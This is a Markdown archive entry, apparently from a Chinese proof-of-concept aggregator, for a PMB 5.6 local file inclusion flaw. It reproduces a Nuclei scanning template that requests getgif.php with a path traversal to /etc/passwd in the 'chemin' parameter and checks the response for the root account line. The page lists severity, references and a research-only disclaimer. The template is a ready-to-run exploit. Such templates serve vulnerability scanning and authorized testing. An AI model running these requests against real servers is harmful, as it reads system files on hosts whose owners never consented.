---
title: 'pmb-directory-traversal: PMB 5.6 - Local File Inclusion'
cve: ''
severity: 高危
type: ''
vendor: sigb
product: PMB
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/other/pmb-directory-traversal.yaml
biupoc_url: https://poc.biu.life/ti/ogABajagmHpVfIr_l6St0xsw8xSa4BiCZimevq1qtqetPTgWwR9toFZOVhslNWReMKimVbDedAueRdk2hNU9knVSabbOodwu7xeFejtYmQ
references:
- https://www.exploit-db.com/exploits/49054
- https://www.vulncheck.com/advisories/pmb-chemin-local-file-disclosure
- https://nvd.nist.gov/vuln/detail/CVE-2020-36970
- https://www.sentinelone.com/vulnerability-database/cve-2020-36970/
- https://beaglesecurity.com/blog/vulnerability/pmb-chemin-local-file-disclosure.html
- https://packetstormsecurity.com/files/160072/PMB-5.6-Local-File-Disclosure-Directory-Traversal.html
- https://cxsecurity.com/issue/WLB-2020110124
- https://github.com/ping-0day/templates/blob/main/pmb-directory-traversal.yaml
- https://s4e.io/tools/pmb-local-file-inclusion-lfi
---

# pmb-directory-traversal: PMB 5.6 - Local File Inclusion

> 数据来源：[BiuPoC](https://poc.biu.life/ti/ogABajagmHpVfIr_l6St0xsw8xSa4BiCZimevq1qtqetPTgWwR9toFZOVhslNWReMKimVbDedAueRdk2hNU9knVSabbOodwu7xeFejtYmQ) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：PMB
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

PMB 5.6 is vulnerable to local file inclusion because the PMB Gif Image is not sanitizing the content of the 'chemin' parameter.

## PoC

```yaml
id: pmb-directory-traversal

info:
  name: PMB 5.6 - Local File Inclusion
  author: geeknik
  severity: high
  description: PMB 5.6 is vulnerable to local file inclusion because the PMB Gif Image is not sanitizing the content of the 'chemin' parameter.
  reference:
    - https://packetstormsecurity.com/files/160072/PMB-5.6-Local-File-Disclosure-Directory-Traversal.html
  classification:
    cvss-metrics: CVSS:3.0/AV:N/AC:L/PR:N/UI:N/S:U/C:H/I:N/A:N
    cvss-score: 7.5
    cwe-id: CWE-22
  metadata:
    max-request: 2
  tags: lfi,packetstorm,vuln

http:
  - method: GET
    path:
      - "{{BaseURL}}/opac_css/getgif.php?chemin=../../../../../../etc/passwd&nomgif=tarik"
      - "{{BaseURL}}/pmb/opac_css/getgif.php?chemin=../../../../../../etc/passwd&nomgif=tarik"

    stop-at-first-match: true

    matchers-condition: and
    matchers:
      - type: regex
        regex:
          - "root:.*:0:0:"

      - type: status
        status:
          - 200
# digest: 490a0046304402204855834ce2786aecec6b9d6f4dce32fa97217b0a510c094848d3388aa8209ddb022048a31cf1f7183676e3154d5bb5eb06d404050fe816db7665ac2009400a0cd490:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_pmb-directory-traversal-pmb-5-6-local-file-inclusion.yaml`](../../pocs/2025/2025_pmb-directory-traversal-pmb-5-6-local-file-inclusion.yaml)


## 参考链接

- 来源：https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/other/pmb-directory-traversal.yaml
- https://www.exploit-db.com/exploits/49054
- https://www.vulncheck.com/advisories/pmb-chemin-local-file-disclosure
- https://nvd.nist.gov/vuln/detail/CVE-2020-36970
- https://www.sentinelone.com/vulnerability-database/cve-2020-36970/
- https://beaglesecurity.com/blog/vulnerability/pmb-chemin-local-file-disclosure.html
- https://packetstormsecurity.com/files/160072/PMB-5.6-Local-File-Disclosure-Directory-Traversal.html
- https://cxsecurity.com/issue/WLB-2020110124
- https://github.com/ping-0day/templates/blob/main/pmb-directory-traversal.yaml
- https://s4e.io/tools/pmb-local-file-inclusion-lfi
